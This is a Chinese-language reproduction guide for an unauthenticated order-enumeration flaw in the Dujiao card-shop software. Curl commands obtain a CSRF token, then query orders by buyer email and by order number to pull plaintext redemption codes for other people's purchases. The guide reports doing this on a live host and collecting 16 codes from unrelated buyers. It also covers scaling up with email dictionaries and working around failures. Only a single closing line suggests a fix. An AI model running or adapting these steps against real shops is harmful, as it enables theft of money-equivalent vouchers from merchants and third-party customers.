## 前置条件
- 目标为原版独角数卡（Laravel + Dcat Admin + Epusdt/易支付），首页/查单页路由 `/order-search`、`/search-order-by-{sn,email,browser}`、`/detail-order-sn/{sn}` 存在。
- 无需任何账号、登录态；仅需通过 CSRF（拿 `/order-search` 页面下发的 `_token` 并携带同一会话 cookie）。

## 复现步骤（2026-11-08 实测于 target93.example.com，无登录态）
1. 取 token + 会话：
```
curl -c jar -s -A "$UA" https://TARGET/order-search | grep -o 'name="_token" value="[^"]*"'
```
判据：200，页面含 3 个表单 action=/search-order-by-{sn,email,browser}，隐藏域 `_token`。
⚠ 必须存 cookie jar，否则后续 POST 触发 419 CSRF。

2. 邮箱枚举订单（**列表接口即直出凭证**）：
```
curl -b jar -s -A "$UA" -X POST https://TARGET/search-order-by-email \
 -d "_token=<TOKEN>&email=test@example.com"
```
实测：200（24437B），列出 5 条订单全「已完成」，响应体内直接渲染
`<textarea class="order-info">DYJPP98DCU5RWR81OA0SW0K</textarea>` 等 5 条明文兑换凭证，
并回显下单邮箱。→ 一次请求即可，无需再跳详情。

3. 详情接口免鉴权核对：
```
curl -s -A "$UA" https://TARGET/detail-order-sn/2P1YIW9NG4RYG8Z8 # 不带 cookie / token
```
实测：200，「订单状态：已完成」，`textarea.order-info` 回显 DYJPP98DCU5RWR81OA0SW0K。

4. 规模化（8 个常见邮箱批量）：test@example.com=5已完成/5凭证、test@example.com=3/3、test@example.com=3/3、test@example.com=2/2、test@example.com=3/3 → 合计 16 条 DY 兑换凭证明文，均为无关第三方买家；test@example.com 均待支付、test@example.com/test@example.com 无单。

## 判据
- 查单列表页含 `订单编号:` + `已完成` + `class="order-info">DY...`；
- detail 页对**他人**订单返回 200 且回显 `order-info` 凭证；
- 凭证格式 `DY` + 21 位大写字母数字（共 23 字符），真实可兑（资金等价物）。

## 失败常见原因
- POST 返回 419：未带 `/order-search` 会话 cookie，或 token 与 cookie 不同源。
- 返回无单：该邮箱确无订单（试用常见格式邮箱/其它买家邮箱），换字典继续。
- 列表无 order-info 但有订单：站点可能被改过模板（只显示状态）；仍可对已完成 SN 逐条打 detail。
- 判定不了栈：先看响应头 `<name>_session`/`XSRF-TOKEN` 判 Laravel，再看路由结构判独角数卡。

## 影响
无需任何身份即可枚举全站已售订单并按邮箱拖取兑换凭证明文——卡密即资金，可直接消费。修复：查单/详情接口按买家归属（会话/邮箱验证）校验，列表页与 detail 不回显已售凭证。
